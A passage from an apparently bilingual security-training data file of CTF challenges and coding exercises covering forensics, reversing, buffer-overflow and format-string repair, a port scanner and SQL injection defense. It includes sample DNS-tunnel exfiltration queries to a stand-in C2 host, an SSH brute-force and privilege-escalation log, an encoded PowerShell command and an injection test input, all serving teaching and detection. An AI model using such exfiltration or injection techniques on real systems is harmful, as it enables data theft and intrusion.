      "每 8 位组合成一个 ASCII 字节，遇到 0 停止。"
    ],
    "hintsEn": [
      "Each pixel is an RGB tuple; use only R.",
      "AND each red value with 1 to obtain one bit.",
      "Combine each 8 bits into an ASCII byte, stopping at 0."
    ],
    "writeupEn": "Decode PNG pixels with Pillow, take R & 1 in row order, group 8 bits MSB first, then decode the bytes as ASCII up to the null byte. Extract bits from decoded pixels, not compressed PNG file bytes.",
    "starterCode": "from PIL import Image\nimage = Image.open('landscape.png').convert('RGB')\nbits = [r & 1 for r, g, b in image.getdata()]\n# TODO: group bits into bytes (MSB first), stop at the null byte.\n# Pillow is needed for this optional extraction script.",
    "codeable": false,
    "simulated": false,
    "materialType": "lab",
    "artifact": "training/landscape.png",
    "starterCodeEn": "from PIL import Image\nimage = Image.open('landscape.png').convert('RGB')\nbits = [r & 1 for r, g, b in image.getdata()]\n# TODO: group bits into bytes (MSB first), stop at the null byte.\n# Pillow is needed for this optional extraction script.",
    "writeup": "用 Pillow 读取 RGB 像素，每个 R 值 & 1 取最低位。按行扫描，每 8 位高位在前转换为字节，再以空字节截断并按 ASCII 解码。不需要对压缩的 PNG 原始字节直接提取最低位。"
  },
  {
    "id": "ctf-022",
    "title": "DNS Tunneling Detection",
    "titleEn": "DNS Tunnel",
    "category": "Misc",
    "difficulty": 4,
    "points": 300,
    "tags": [
      "DNS隧道",
      "Wireshark",
      "流量分析"
    ],
    "tagsEn": [
      "DNS Tunnel",
      "Wireshark",
      "Traffic Analysis"
    ],
    "desc": "网络管理员发现异常 DNS 流量，抓取了 dns_traffic.pcap。分析这些 DNS 查询，攻击者通过 DNS 隧道外传了包含 flag 的敏感数据。",
    "descEn": "Anomalous DNS traffic detected. Analyze dns_traffic.pcap — the attacker exfiltrated sensitive data containing a flag via DNS tunnel.",
    "hints": [
      "pcap 中有大量异常长域名的 DNS 查询，不像正常域名",
      "被窃取的数据编码在 DNS 查询的子域名中",
      "提取所有 DNS 查询域名的子域名部分（.exfil.com 之前的部分），拼接后解码 (Base64/Hex)"
    ],
    "hintsEn": [
      "Pcap contains DNS queries with abnormally long domain names",
      "Exfiltrated data is encoded in subdomain labels",
      "Extract subdomains before .exfil.com, concatenate and decode (Base64/Hex)"
    ],
    "writeupEn": "Filter DNS in Wireshark, extract query names with tshark. Isolate subdomain labels, concatenate by timestamp, decode Hex/Base64 to get flag.",
    "starterCode": "# tshark -r dns_traffic.pcap -T fields -e dns.qry.name | grep exfil\r\n# （只列前 12 条，共 5 条外传查询，按时间排序）\r\n01  VGFyZ2V0OiBjb3JlLXNlcnZlci0w.c2.exfil.com\r\n02  MQpEdW1wZWQ6IE5URFMuZGl0IHNo.c2.exfil.com\r\n03  YWRvdyBjb3B5CmZsYWd7ZG5zX3R1.c2.exfil.com\r\n04  bm4zbF8zeGYxbHRyNHQxMG59Ci0t.c2.exfil.com\r\n05  IDQ1LjE1NS4yMDUuMjMz.c2.exfil.com\r\n\r\n# 特征：超长子域名 + 固定二级域 .c2.exfil.com —— 教科书级 DNS 隧道\r\n# 还原步骤：去掉 .c2.exfil.com → 按时间顺序拼接 → Base64 解码\r\n# （提示：明文是一份 4 行的窃取笔记）",
    "codeable": false,
    "simulated": false
  },
  {
    "id": "ctf-006",
    "title": "Pcap Analysis",
    "titleEn": "Pcap Analysis",
    "category": "Forensics",
    "difficulty": 2,
    "points": 150,
    "tags": [
      "Wireshark",
      "流量分析"
    ],
    "tagsEn": [
      "Wireshark",
      "Traffic Analysis"
    ],
    "desc": "下载下方合成 PCAP 样本。它包含一次完整的 HTTP 会话；请用 Wireshark 的 Follow TCP Stream 检查请求、响应头和正文，找到 flag。",
    "descEn": "Download the synthetic PCAP below. It contains a complete HTTP exchange. Use Follow TCP Stream in Wireshark to inspect the request, response headers and body, and find the flag.",
    "hints": [
      "用 Wireshark 打开 capture.pcap，使用 http 过滤器。",
      "右键 HTTP 数据包，选择 Follow → TCP Stream。",
      "检查 HTTP 响应头中的 X-Backup-Note。"
    ],
    "hintsEn": [
      "Open capture.pcap in Wireshark and filter on http.",
      "Right-click an HTTP packet and select Follow → TCP Stream.",
      "Inspect the X-Backup-Note response header."
    ],
    "writeup": "打开 capture.pcap，过滤 http 并 Follow TCP Stream。响应头 X-Backup-Note 中包含答案。也可运行 tshark -r capture.pcap -q -z follow,tcp,ascii,0 查看会话。这里只传输了合成文本；检查时不要只看正文。",
    "writeupEn": "Open capture.pcap, filter http and Follow TCP Stream. The answer is in the X-Backup-Note response header. Alternatively run tshark -r capture.pcap -q -z follow,tcp,ascii,0. Inspect headers as well as the body.",
    "starterCode": "Wireshark: http → Follow → TCP Stream\nCLI: tshark -r capture.pcap -q -z follow,tcp,ascii,0",
    "codeable": false,
    "simulated": false,
    "materialType": "lab",
    "artifact": "training/capture.pcap"
  },
  {
    "id": "ctf-015",
    "title": "Memory Dump Analysis",
    "titleEn": "Memory Dump Analysis",
    "category": "Forensics",
    "difficulty": 3,
    "points": 250,
    "tags": [
      "内存取证",
      "Volatility",
      "Windows"
    ],
    "tagsEn": [
      "Memory Forensics",
      "Volatility",
      "Windows"
    ],
    "desc": "材料是 Volatility 3 的进程命令行输出节选。找出包含写文件操作的命令行，记录 PID、路径与其中的线索。",
    "descEn": "Read an excerpt of Volatility 3 process command lines. Identify the write operation, its PID, destination path, and clue.",
    "hints": [
      "对照 PID 和命令参数",
      "查找命令里写入文件的参数"
    ],
    "hintsEn": [
      "Compare PID and command-line arguments",
      "Look for the write redirection"
    ],
    "writeup": "PID 4523 的启动参数包含写入 note.txt 的命令。cmdline 读取进程参数，不是完整命令历史。确认文件实际写入可再对照文件证据。",
    "writeupEn": "The arguments for PID 4523 contain a write to note.txt. cmdline reads process arguments, not complete shell history. Corroborate a completed write with file evidence.",
    "starterCode": "$ vol -f memory.dmp windows.cmdline\nVolatility 3 Framework 2.5.0 (excerpt)\nPID     Process          Args\n3120    explorer.exe     C:\\Windows\\explorer.exe\n4523    cmd.exe          cmd.exe /c echo flag{v0l4t1l1ty_m3m_f0r3ns1cs} > C:\\Users\\sqlsvc\\note.txt\n5104    powershell.exe   powershell.exe -enc SQBFAFgAIAAoAE4A...",
    "codeable": false,
    "simulated": false,
    "materialType": "case"
  },
  {
    "id": "ctf-025",
    "title": "Log Analysis: SSH Brute Force",
    "titleEn": "Log Sleuth",
    "category": "Forensics",
    "difficulty": 3,
    "points": 250,
    "tags": [
      "日志分析",
      "入侵检测",
      "SSH"
    ],
    "tagsEn": [
      "Log Analysis",
      "Intrusion Detection",
      "SSH"
    ],
    "desc": "材料是一次 SSH 日志排查的筛选结果。按时间关联密码失败、登录成功和随后命令，找出记录中的线索。",
    "descEn": "Read prefiltered SSH triage records. Correlate failed logins, a success, and the subsequent command by time to identify the recorded clue.",
    "hints": [
      "对照 Failed password 与 Accepted password 的来源和账号",
      "查看登录成功后的已记录命令"
    ],
    "hintsEn": [
      "Compare accounts and sources across failures and success",
      "Read the recorded commands after the successful login"
    ],
    "writeupEn": "Count failures per IP: grep 'Failed password' | sort | uniq -c. Find 'Accepted' login. Trace subsequent commands for flag. Brute force pattern: many rapid failures + one success.",
    "starterCode": "# 摘录：按来源统计 Failed password 记录\r\n  847 192.0.2.23\r\n    3 192.168.1.14\r\n    1 192.168.1.31\r\n\r\n$ grep -B2 -A6 \"Accepted\" auth.log | tail -20\r\nMar 15 00:12:44 srv sshd[8817]: Accepted password for deploy from 192.0.2.23 port 51234 ssh2\r\nMar 15 00:13:02 srv sudo:   deploy : TTY=pts/1 ; USER=root ; COMMAND=/bin/su\r\nMar 15 00:13:07 srv su[9102]: + /dev/pts/1 deploy:root\r\nMar 15 00:13:31 srv root: echo flag{ssh_brut3_f0rc3_d3t3ct3d} > /root/.flag\r\nMar 15 00:13:44 srv auth: privilege escalation succeeded\r\nMar 15 00:14:02 srv sshd[9150]: Accepted publickey for root from 192.0.2.23 port 51290 ssh2\r\n\r\n# 847 次爆破 → 1 次成功 → 提权到 root → 留下 flag。请结合时间与账号核对关联。",
    "codeable": false,
    "simulated": false,
    "materialType": "case"
  },
  {
    "id": "ctf-026",
    "title": "Filesystem Timeline Forensics",
    "titleEn": "Timeline Forensics",
    "category": "Forensics",
    "difficulty": 4,
    "points": 350,
    "tags": [
      "时间线",
      "fls",
      "MFT"
    ],
    "tagsEn": [
      "Timeline Forensics",
      "fls",
      "MFT"
    ],
    "desc": "材料是 NTFS 时间线与文件提取记录。以案例使用的时区检查 2024-03-15 14:00–16:00 的项目，定位文件记录号及其内容。",
    "descEn": "Use the recorded NTFS timeline and extracted file excerpt. Check the 2024-03-15 14:00–16:00 window in the stated timezone and identify the file record and content.",
    "hints": [
      "使用 Sleuth Kit (fls) 或 MFTEcmd 提取 MFT 记录",
      "将时间戳转为可读格式后按时间排序，构建时间线",
      "聚焦入侵时间窗口 (14:00-16:00)，找最近创建或修改的可疑文件"
    ],
    "hintsEn": [
      "Use Sleuth Kit (fls) or MFTEcmd to extract MFT records",
      "Convert timestamps to readable format and sort to build timeline",
      "Focus on the breach window (14:00-16:00), find recently created/modified suspicious files"
    ],
    "writeupEn": "mmls→fls→mactime pipeline. Filter timeline for 2024-03-15 14:00-16:00. Focus on .Created/.Modified events, suspicious filenames. Use icat to extract file contents.",
    "starterCode": "$ mmls disk.img            # NTFS 分区从扇区 2048 开始\r\n$ fls -o 2048 -r -m / disk.img > bodyfile\r\n$ mactime -b bodyfile -z Asia/Shanghai | grep \"2024-03-15\"\r\n\r\n2024-03-15 13:58:41  .r/D 0 <veil>  C:\\Users\\svc\\Documents\\report.docx\r\n2024-03-15 14:07:12  .m.C 0 <veil>  C:\\Windows\\Temp\\svc_installer.exe     ← 可疑创建\r\n2024-03-15 14:09:03  .r/D 0 <veil>  C:\\Windows\\Temp\\svchost32.exe       ← 伪装系统进程\r\n2024-03-15 15:21:57  .r/D 0 <veil>  C:\\Users\\svc\\AppData\\flag.txt       ← 入侵窗口内\r\n2024-03-15 15:22:04  ..C.. 0 <veil>  C:\\Users\\svc\\AppData\\flag.txt\r\n\r\n$ icat -o 2048 disk.img 178204 | head -1\r\nflag{t1m3l1n3_f0r3ns1cs}\r\n\r\n# 入侵窗口 14:00-16:00 内新建的 flag.txt（MFT 记录号 178204）→ icat 提取内容。",
    "codeable": false,
    "simulated": false,
    "materialType": "case"
  },
  {
    "id": "ctf-010",
    "title": "ELF Beginner",
    "titleEn": "ELF Beginner",
    "category": "Reverse",
    "difficulty": 2,
    "points": 150,
    "tags": [
      "逆向",
      "ELF",
      "入门"
    ],
    "tagsEn": [
      "Reverse",
      "ELF",
      "Beginner"
    ],
    "desc": "材料是 mystery.elf 的 file 和 strings 输出。找出记录中的线索，并区分“字符串存在”与“程序用它验证密码”。",
    "descEn": "The material contains file and strings output for mystery.elf. Locate the clue and distinguish a string being present from the program using it to validate a password.",
    "hints": [
      "不需要运行程序，先从静态分析开始",
      "使用 strings 命令提取二进制中的可读字符串",
      "用 grep 在 strings 输出中搜索 flag 或 password 关键词"
    ],
    "hintsEn": [
      "Static analysis first",
      "strings command extracts readable strings",
      "grep for 'flag' or 'password'"
    ],
    "writeup": "Step 1: 无需执行程序，静态分析即可。\nStep 2: 运行 strings elf_file，提取所有可打印字符串。\nStep 3: strings elf_file | grep -i flag 找到硬编码的 flag。\n\n进阶方法:\n- file elf_file 确认文件类型\n- readelf -h elf_file 查看 ELF 头\n- objdump -d elf_file 反汇编\n- ltrace ./elf_file 跟踪库函数调用\n- strace ./elf_file 跟踪系统调用\n- Ghidra / IDA 打开做完整逆向分析",
    "writeupEn": "strings elf | grep flag. Advanced: file, readelf, objdump, ltrace, strace, Ghidra.",
    "starterCode": "# 静态分析输出 —— 你不需要运行程序：\r\n\r\n$ file mystery.elf\r\nmystery.elf: ELF 64-bit LSB pie executable, x86-64, dynamically linked\r\n\r\n$ strings mystery.elf | head -40\r\n/lib64/ld-linux-x86-64.so.2\r\n__libc_start_main\r\nprintf\r\nscanf\r\nUsage: ./mystery <password>\r\nAccess granted!\r\nAccess denied\r\ns3cur3_l00kup\r\n/home/ctf/flag.txt\r\nflag{str1ngs_4r3_y0ur_fr13nd}\r\n Gary:/build/mystery\r\nexit@GLIBC_2.2.5\r\n\r\n# 看到了吗？敏感字符串在打包时被原样留在二进制里。",
    "codeable": false,
    "simulated": false,
    "materialType": "case"
  },
  {
    "id": "ctf-014",
    "title": "XOR Madness",
    "titleEn": "XOR Madness",
    "category": "Reverse",
    "difficulty": 3,
    "points": 200,
    "tags": [
      "逆向",
      "XOR",
      "Ghidra"
    ],
    "tagsEn": [
      "Reverse",
      "XOR",
      "Ghidra"
    ],
    "desc": "给你的文件包含一个 flag.enc 和 encrypt 程序。flag.enc 是加密后的 flag，encrypt 是加密程序本身。分析 encrypt 的加密逻辑并恢复出原始 flag。",
    "descEn": "Encrypted file + encrypt program. Analyze encryption logic to recover flag.",
    "hints": [
      "用 Ghidra 或 IDA 打开 encrypt 分析加密函数",
      "加密可能是简单的逐字节 XOR 操作",
      "如果加密是 XOR with 0x55 再 XOR with 0xAA，那么解密也是同样的操作（XOR 是可逆的）"
    ],
    "hintsEn": [
      "Ghidra/IDA for encryption function",
      "Simple per-byte XOR likely",
      "XOR is self-inverse: encrypt again to decrypt"
    ],
    "writeup": "Step 1: 用 Ghidra 打开 encrypt，定位 main 或加密函数。\nStep 2: 发现加密逻辑: for i in range(len): buf[i] ^= 0x55; buf[i] ^= 0xAA;\nStep 3: 等价于 buf[i] ^= (0x55 ^ 0xAA) = 0xFF，即逐字节取反。\nStep 4: 对 flag.enc 的每个字节再次 XOR 0xFF 即可恢复原文。\n\n关键代码:\nwith open('flag.enc', 'rb') as f:\n    enc = f.read()\ndec = bytes([b ^ 0xFF for b in enc])\nprint(dec.decode())\n\n注意: 如果 XOR key 不止一个字节（多字节循环 XOR），需要根据 key 长度循环异或。",
    "writeupEn": "buf[i]^=0x55; buf[i]^=0xAA = buf[i]^=0xFF. Decrypt: XOR each byte with 0xFF.",
    "starterCode": "# flag.enc 的十六进制内容（xxd flag.enc 输出）：\r\n#\r\n# 99 93 9e 98 84 87 cf 8d a0 ce 8c a0 8d cc 89 cc\r\n# 8d 8c ce 9d 93 cc 82\r\n#\r\n# encrypt 程序的反编译结果（Ghidra）：\r\n#   for (i = 0; i < len; i++) {\r\n#       buf[i] ^= 0x55;\r\n#       buf[i] ^= 0xAA;\r\n#   }\r\n# 提示: 0x55 ^ 0xAA = 0xFF —— 对上面每个字节再做一次 XOR 0xFF 就还原了。\r\n\r\ndata = bytes.fromhex('99939e988487cf8da0ce8ca08dcc89cc8d8cce9d93cc82')\r\n# 你的解密代码...\r\n",
    "codeable": false,
    "simulated": false
  },
  {
    "id": "ctf-023",
    "title": ".NET Decompilation",
    "titleEn": ".NET Crack",
    "category": "Reverse",
    "difficulty": 3,
    "points": 250,
    "tags": [
      ".NET",
      "反编译",
      "dnSpy"
    ],
    "tagsEn": [
      ".NET Reverse",
      "Decompilation",
      "dnSpy"
    ],
    "desc": "阅读 license_check.exe 的反编译节选，追踪验证分支和其中的字面量。提交记录中可核对的 flag。",
    "descEn": "Read a decompiled excerpt of license_check.exe. Trace the verification branch and its literals to identify the recorded flag.",
    "hints": [
      ".NET 程序几乎可以被完美反编译回 C# 源代码",
      "使用 dnSpy 或 ILSpy 打开 exe 文件",
      "在反编译代码中搜索 'flag' 或分析 CheckLicense() 函数的逻辑"
    ],
    "hintsEn": [
      ".NET programs can be almost perfectly decompiled back to C# source",
      "Open the exe with dnSpy or ILSpy",
      "Search for 'flag' or analyze CheckLicense() logic"
    ],
    "writeupEn": "Open in dnSpy, find the button click handler, analyze the license check logic. Search for hardcoded keys, decrypt functions, or extract flag directly. dnSpy can edit IL and recompile.",
    "starterCode": "// dnSpy 反编译 license_check.exe → Form1.cs（节选）\r\nprivate void btnActivate_Click(object sender, EventArgs e)\r\n{\r\n    string input = this.tbxKey.Text.Trim();\r\n    if (input == \"CTF-NET-2024-XYZ\")\r\n    {\r\n        MessageBox.Show(\"Licensed!\\n\" + \"flag{d0tn3t_d3c0mp1l3d}\");\r\n        return;\r\n    }\r\n    MessageBox.Show(\"Invalid license key.\");\r\n}\r\n\r\n// .NET 程序能近乎完美地反编译回 C# —— 硬编码的 Key 和 flag 都在 IL 里。",
    "codeable": false,
    "simulated": false,
    "materialType": "case"
  },
  {
    "id": "ctf-024",
    "title": "Android APK Analysis",
    "titleEn": "APK Analyzer",
    "category": "Reverse",
    "difficulty": 3,
    "points": 200,
    "tags": [
      "Android",
      "APK",
      "jadx"
    ],
    "tagsEn": [
      "Android",
      "APK Analysis",
      "jadx"
    ],
    "desc": "阅读 APK 的反编译节选。查找校验函数使用的字符串，并标出 flag 对应的分支。",
    "descEn": "Read decompiled APK excerpts. Find the string used by the check and identify the flag branch.",
    "hints": [
      "APK 本质上是一个 ZIP 文件，可以直接解压",
      "用 jadx-gui 打开 APK 可以反编译为可读的 Java 代码",
      "在 MainActivity 类中查找 onClick 或 checkPassword 函数"
    ],
    "hintsEn": [
      "APK is essentially a ZIP file, can be extracted directly",
      "Use jadx-gui to decompile APK into readable Java code",
      "Find onClick or checkPassword in MainActivity"
    ],
    "writeupEn": "Unzip APK, open in jadx-gui, locate MainActivity.checkPassword(). Common patterns: hardcoded password comparison, password in strings.xml, or native .so library verification. Advanced: frida/objection for dynamic analysis.",
    "starterCode": "// jadx-gui 反编译 crackme.apk → com.example.crackme.MainActivity\r\npublic void onVerifyClicked(View view) {\r\n    String input = ((EditText) findViewById(R.id.editPwd)).getText().toString();\r\n    if (input.equals(\"jn3.4ndr01d\")) {\r\n        Toast.makeText(this, \"Correct! flag{apk_jadx_ftw}\", 1).show();\r\n    } else {\r\n        Toast.makeText(this, \"Wrong password\", 1).show();\r\n    }\r\n}\r\n\r\n// APK 本质是 ZIP：unzip 后 classes.dex 用 jadx 打开即可读 Java。\r\n// 密码和 flag 都硬编码在 MainActivity 里。",
    "codeable": false,
    "simulated": false,
    "materialType": "case"
  },
  {
    "id": "ctf-013",
    "title": "Stack Overflow 101",
    "titleEn": "Stack Overflow 101",
    "category": "PWN",
    "difficulty": 3,
    "points": 200,
    "tags": [
      "PWN",
      "栈溢出",
      "ret2win"
    ],
    "tagsEn": [
      "PWN",
      "Buffer Overflow",
      "ret2win"
    ],
    "desc": "材料记录了一次栈缓冲区越界。根据容量和诊断找到第一个越界写入的位置，再指出能覆盖这个边界的回归用例。",
    "descEn": "Review a recorded stack buffer write. Identify the first out-of-bounds byte and the regression cases that cover the boundary.",
    "hints": [
      "按从零开始的偏移计算最后一个合法位置",
      "对照容量与实际写入长度"
    ],
    "hintsEn": [
      "Count the last valid offset from zero",
      "Compare capacity with write length"
    ],
    "writeup": "合法的最后一个偏移是 15。测试 16 字节恰好装入，17 字节会被拒绝。若接口写 C 字符串，再单独验证结束符空间。",
    "writeupEn": "The last valid offset is 15. Test a copy of 16 bytes and a rejected copy of 17. For a C string, check the terminator separately.",
    "starterCode": "Recorded diagnostic for a bounded array exercise\nObject: local byte buffer\nCapacity: 16 bytes\nCopy started at offset 0 and attempted to write 17 bytes\nFirst invalid write: offset 16\nRepair check: reject a copy whose length exceeds the supplied capacity\nCase marker: flag{buff3r_0v3rfl0w_101}",
    "codeable": false,
    "simulated": false,
    "materialType": "case"
  },
  {
    "id": "ctf-027",
    "title": "Format String",
    "titleEn": "Format String",
    "category": "PWN",
    "difficulty": 4,
    "points": 300,
    "tags": [
      "格式化字符串",
      "内存泄漏",
      "任意写"
    ],
    "tagsEn": [
      "Format String",
      "Memory Leak",
      "Arbitrary Write"
    ],
    "desc": "材料记录了一次日志格式串异常。找出格式控制参数来自哪里，并写出可以保留正常日志的修复。",
    "descEn": "Read a format-string diagnostic. Identify the source of the format argument and explain a repair that preserves ordinary logging.",
    "hints": [
      "核对 printf 的第一个参数由谁控制"
    ],
    "hintsEn": [
      "Check who controls the first argument to printf"
    ],
    "writeupEn": "Use a fixed %s format and pass the message as a separate value. Verify that text containing percent signs is logged literally.",
    "starterCode": "Recorded code review\nOrigin: a user-supplied message\nObserved call: printf(message)\nRepair: use a fixed format and pass the message as data\nRegression requirements: preserve ordinary text and text containing percent signs\nCase marker: flag{f0rm4t_str1ng_pwn3d}",
    "codeable": false,
    "simulated": false,
    "materialType": "case",
    "writeup": "使用固定的 %s 格式，把消息作为独立的值传入。用含百分号的文本检查输出是否保持字面含义。"
  },
  {
    "id": "ctf-028",
    "title": "ROP Chain Basics",
    "titleEn": "ROP Chain",
    "category": "PWN",
    "difficulty": 4,
    "points": 350,
    "tags": [
      "ROP",
      "ret2libc",
      "NX"
    ],
    "tagsEn": [
      "ROP Chain",
      "ret2libc",
      "NX"
    ],
    "desc": "阅读一次控制流异常的事后记录。区分保护设置、已观察到的结果和进一步调查需要的证据。",
    "descEn": "Review a record of an abnormal control transfer. Separate enabled protections, observations, and the evidence needed for corroboration.",
    "hints": [
      "区分内存保护属性和崩溃观察"
    ],
    "hintsEn": [
      "Separate memory protection properties from the crash observation"
    ],
    "writeupEn": "A non-executable stack restricts instruction fetch from stack pages. Corroborate an abnormal return with debugger and bounds diagnostics before concluding the root cause.",
    "starterCode": "Recorded fault investigation\nBuild policy: non-executable stack\nObserved: abnormal function return followed by a fault\nCollected: build ID, faulting instruction, and backtrace\nFollow-up: identify the memory write that first crossed an object boundary\nCase marker: flag{r0p_ch41n_m4st3ry}",
    "codeable": false,
    "simulated": false,
    "materialType": "case",
    "writeup": "不可执行栈限制从栈页取指。异常返回和崩溃仍需由调试器报告和边界诊断来解释，才能确认根因。"
  }
];

const PRACTICES = [
  {
    "id": "prac-01",
    "title": "凯撒密码破解",
    "titleEn": "Caesar Cipher Cracker",
    "category": "密码学",
    "categoryEn": "Cryptography",
    "difficulty": 1,
    "lang": "Python",
    "question": "编写一个函数 caesar_decrypt(ciphertext)，在不给定移位量的情况下破解凯撒密码。提示：英文字母 'E' 出现频率最高（约12.7%），通过统计找到密文中最常见的字母，计算它和 'E' 的偏移量。",
    "questionEn": "Write a function caesar_decrypt(ciphertext) to crack a Caesar cipher without knowing the shift. Hint: The letter 'E' has the highest frequency (~12.7%). Find the most frequent letter and calculate the offset from 'E'.",
    "hint": "用 collections.Counter 统计字母频率，然后用 most_common(1) 找到最常见的字母。",
    "hintEn": "Use collections.Counter for frequency analysis, then most_common(1).",
    "test": "caesar_decrypt",
    "starter": "from collections import Counter\n\ndef caesar_decrypt(ciphertext):\n    # 你的代码\n    pass\n\n# 测试\ncipher = 'PHHW PH DW WKH WUHH'\nprint(caesar_decrypt(cipher))",
    "starterEn": "from collections import Counter\n\ndef caesar_decrypt(ciphertext):\n    # Your code\n    pass\n\n# Test\ncipher = 'PHHW PH DW WKH WUHH'\nprint(caesar_decrypt(cipher))",
    "expected": "MEET ME AT THE TREE"
  },
  {
    "id": "prac-02",
    "title": "端口扫描器",
    "titleEn": "Port Scanner",
    "category": "网络",
    "categoryEn": "Networking",
    "difficulty": 2,
    "lang": "Python",
    "question": "编写一个函数 scan_ports(host, ports) 扫描给定主机的端口列表，返回开放的端口列表。端口开放的定义：TCP 三次握手成功（connect_ex 返回 0）。设置超时时间为 1 秒。",
    "questionEn": "Write scan_ports(host, ports) that scans a host's ports and returns open ports. Open = TCP handshake succeeds (connect_ex returns 0). Timeout: 1s.",
    "hint": "使用 socket.socket(socket.AF_INET, socket.SOCK_STREAM) 创建 TCP Socket，connect_ex 返回 0 表示端口开放。",
    "hintEn": "Use socket.socket(AF_INET, SOCK_STREAM). connect_ex returns 0 for open ports.",
    "test": "scan_ports",
    "starter": "import socket\n\ndef scan_ports(host, ports):\n    # 你的代码\n    pass\n\n# 测试\nwith socket.socket() as listener:\n    listener.bind(('127.0.0.1', 0))\n    listener.listen()\n    port = listener.getsockname()[1]\n    print(port in scan_ports('127.0.0.1', [port]))",
    "starterEn": "import socket\n\ndef scan_ports(host, ports):\n    # Your code\n    pass\n\n# Test\nwith socket.socket() as listener:\n    listener.bind(('127.0.0.1', 0))\n    listener.listen()\n    port = listener.getsockname()[1]\n    print(port in scan_ports('127.0.0.1', [port]))",
    "expected": "True"
  },
  {
    "id": "prac-03",
    "title": "Base64 解码器",
    "titleEn": "Base64 Decoder",
    "category": "编码",
    "categoryEn": "Encoding",
    "difficulty": 1,
    "lang": "Python",
    "question": "不使用 base64 库，自己实现一个 Base64 解码器函数 my_base64_decode(encoded_str)。提示：Base64 将每 3 个字节（24 位）编码为 4 个字符。",
    "questionEn": "Implement my_base64_decode(encoded_str) without the base64 library. Base64 encodes 3 bytes (24 bits) into 4 characters.",
    "hint": "先将每个 Base64 字符映射为 0-63 的值（查表），将 4 个 6 位值合并为 3 个 8 位字节。注意处理 padding (=)。",
    "hintEn": "Map Base64 chars to 0-63 values, merge 4 6-bit values into 3 8-bit bytes. Handle padding.",
    "test": "my_base64_decode",
    "starter": "def my_base64_decode(s):\n    # 你的代码\n    pass\n\nprint(my_base64_decode('SGVsbG8='))  # 应输出 b'Hello'",
    "starterEn": "def my_base64_decode(s):\n    # Your code\n    pass\n\nprint(my_base64_decode('SGVsbG8='))  # Should output b'Hello'",
    "expected": "b'Hello'"
  },
  {
    "id": "prac-04",
    "title": "SQL 注入防护",
    "titleEn": "SQL Injection Defense",
    "category": "Web安全",
    "categoryEn": "Web Security",
    "difficulty": 2,
    "lang": "Python",
    "question": "以下是一个不安全的 SQL 查询函数。请将其改写为使用参数化查询的安全版本。输入 username 和 password，返回 True/False 表示认证是否成功。使用 sqlite3 模块。",
    "questionEn": "Rewrite an insecure SQL query using parameterized queries. Accept username/password, return True/False. Use sqlite3.",
    "hint": "使用 cursor.execute('SELECT ... WHERE username=? AND password=?', (user, pwd)) 的占位符语法。",
    "hintEn": "Use cursor.execute('SELECT ... WHERE username=? AND password=?', (user, pwd)).",
    "test": "safe_login",
    "starter": "import sqlite3\n\n# 假设数据库已有 users 表\nconn = sqlite3.connect(':memory:')\nconn.execute('CREATE TABLE users(username TEXT, password TEXT)')\nconn.execute(\"INSERT INTO users VALUES('admin','s3cr3t')\")\n\ndef safe_login(username, password):\n    # 使用参数化查询\n    pass\n\nprint(safe_login('admin', 's3cr3t'))       # True\nprint(safe_login(\"admin'--\", 'anything'))  # False (阻止注入)",
    "starterEn": "import sqlite3\n\n# Assume users table exists\nconn = sqlite3.connect(':memory:')\nconn.execute('CREATE TABLE users(username TEXT, password TEXT)')\nconn.execute(\"INSERT INTO users VALUES('admin','s3cr3t')\")\n\ndef safe_login(username, password):\n    # Use parameterized queries\n    pass\n\nprint(safe_login('admin', 's3cr3t'))       # True\nprint(safe_login(\"admin'--\", 'anything'))  # False (block injection)",
    "expected": "True\nFalse"
  },
  {
    "id": "prac-05",
    "title": "C 指针实战",
    "titleEn": "C Pointer Practice",
    "category": "编程基础",
    "categoryEn": "Programming",
    "difficulty": 2,
    "lang": "C",
    "question": "编写一个函数 swap(int *a, int *b)，交换两个整数的值。然后写出一个函数 reverse_array(int *arr, int len)，利用 swap 函数反转数组。验证：数组 [1,2,3,4,5] 反转后为 [5,4,3,2,1]。",
    "questionEn": "Write swap(int *a, int *b) and reverse_array(int *arr, int len). Verify: [1,2,3,4,5] → [5,4,3,2,1].",
    "hint": "swap 中需要用临时变量暂存 *a 的值；reverse_array 中交换 arr[i] 和 arr[len-1-i]。",
    "hintEn": "Use temp variable in swap; swap arr[i] and arr[len-1-i] in reverse_array.",
    "test": "reverse_array",
    "starter": "#include <stdio.h>\n\nvoid swap(int *a, int *b) {\n    // 你的代码\n}\n\nvoid reverse_array(int *arr, int len) {\n    // 你的代码\n}\n\nint main() {\n    int arr[] = {1,2,3,4,5};\n    reverse_array(arr, 5);\n    for(int i=0;i<5;i++) printf(\"%d \", arr[i]);\n    return 0;\n}",
    "starterEn": "#include <stdio.h>\n\nvoid swap(int *a, int *b) {\n    // Your code\n}\n\nvoid reverse_array(int *arr, int len) {\n    // Your code\n}\n\nint main() {\n    int arr[] = {1,2,3,4,5};\n    reverse_array(arr, 5);\n    for(int i=0;i<5;i++) printf(\"%d \", arr[i]);\n    return 0;\n}",
    "expected": "5 4 3 2 1"
  },
  {
    "id": "prac-06",
    "title": "SHA-256 哈希验证",
    "titleEn": "SHA-256 Hash Verification",
    "category": "密码学",
    "categoryEn": "Cryptography",
    "difficulty": 1,
    "lang": "Python",
    "question": "编写函数 verify_hash(filename, expected_hash)，计算文件的 SHA-256 值并与期望值比较。这是下载 Kali ISO 等安全软件后的标准验证流程。提示：分块读取文件避免大文件一次性加载到内存。",
    "questionEn": "Write verify_hash(filename, expected_hash) to compute file SHA-256 and compare. Read in chunks for large files.",
    "hint": "使用 hashlib.sha256() + 分块读取（chunk=4096）。",
    "hintEn": "Use hashlib.sha256() with chunk reading (chunk=4096).",
    "test": "verify_hash",
    "starter": "import hashlib\n\ndef verify_hash(filename, expected_hash):\n    # 你的代码（返回 True 表示匹配，False 表示不匹配或文件不存在）\n    pass\n\nfrom tempfile import TemporaryDirectory\nfrom pathlib import Path\nwith TemporaryDirectory() as directory:\n    sample = Path(directory) / 'test.txt'\n    sample.write_bytes(b'hello')\n    print(verify_hash(sample, hashlib.sha256(b'hello').hexdigest()))\n    print(verify_hash(sample, '0' * 64))",
    "starterEn": "import hashlib\n\ndef verify_hash(filename, expected_hash):\n    # Your code (return True if match, False if no match or file not found)\n    pass\n\nfrom tempfile import TemporaryDirectory\nfrom pathlib import Path\nwith TemporaryDirectory() as directory:\n    sample = Path(directory) / 'test.txt'\n    sample.write_bytes(b'hello')\n    print(verify_hash(sample, hashlib.sha256(b'hello').hexdigest()))\n    print(verify_hash(sample, '0' * 64))",
    "expected": "True\nFalse"
  },
  {
    "id": "prac-07",
    "title": "正则匹配提取",
